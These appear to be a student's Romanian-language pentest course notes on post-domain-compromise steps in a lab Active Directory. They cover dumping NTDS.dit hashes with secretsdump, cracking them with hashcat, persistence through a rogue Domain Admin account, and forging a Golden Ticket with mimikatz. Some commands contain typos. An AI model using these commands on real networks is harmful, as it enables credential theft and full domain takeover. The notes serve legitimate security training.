## We've Compromised the Domain - Now What?:
### Post-Domain Compromise Attack Strategy:
DEȚINEM DOMENIUL

ACUM CE FACEM?

Oferă cât mai multă valoare clientului

 • Pune-ți „ochelarii” și repetă procesul

 • Extrage NTDS.dit și sparge parolele

 • Enumeră share-urile pentru informații sensibile

Persistența poate fi importantă

 • Ce facem dacă pierdem accesul de Domain Admin?

 • Crearea unui cont DA poate fi utilă (NU UITA SĂ-L ȘTERGI)

 • Crearea unui Golden Ticket poate fi, de asemenea, utilă.

Probabil fă și un mic dans. 

### Dumping the NTDS.dit:
NTDS.dit

Ce este?

     • O bază de date folosită pentru a stoca datele Active Directory. Aceste date includ:
     • Informații despre utilizatori
     • Informații despre grupuri
     • Descriptori de securitate
     • Și da, și hash-urile de parole

```bash
secretsdump.py MARVEL.local/howkeye:'Password1@'@<fcastle_IP> -just-dc-ntlm #todo run this attack and check 
```
#todo Extragem toate hashurile si pe urma le cracuim cu hashcat 
```bash
hashcat -m 1000 ntds.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 ntds.txt /usr/share/wordlists/rockyou.txt --show 
```

### Golden Ticket Attacks Overview:

Ce este?

    • Când compromitem contul krbtgt, practic deținem întregul domeniu
    • Putem solicita acces la orice resursă sau sistem din domeniu
    • Golden tickets = acces complet la fiecare mașină din domeniu

Obținerea hash-ului krbtgt cu Mimikatz:

    Pentru a crea un Golden Ticket, trebuie să extragem hash-ul NTLM al contului krbtgt.
    Acest cont este responsabil pentru semnarea tuturor biletelor Kerberos din domeniu.
    Dacă îl compromitem → putem genera tichete valide pentru orice user.

### Golden Ticket Attacks:
```bash
mimikatz# ptivilege::debug 
mimikatz# lsadump::lsa /inject /name:krbtgt 
#trebuei sa primim ticketele de kerberos
....

....
mimikatz# kerberos::golden /User:Administrator /domain:marvel.local /sid:<mimikatz# lsadump::lsa /inject /name:krbtgt -> this return our sid> /krbtgt:<ticket_admin> /id:500 /ppt 
misc::cmd #will open new prompt a simple cmd from this user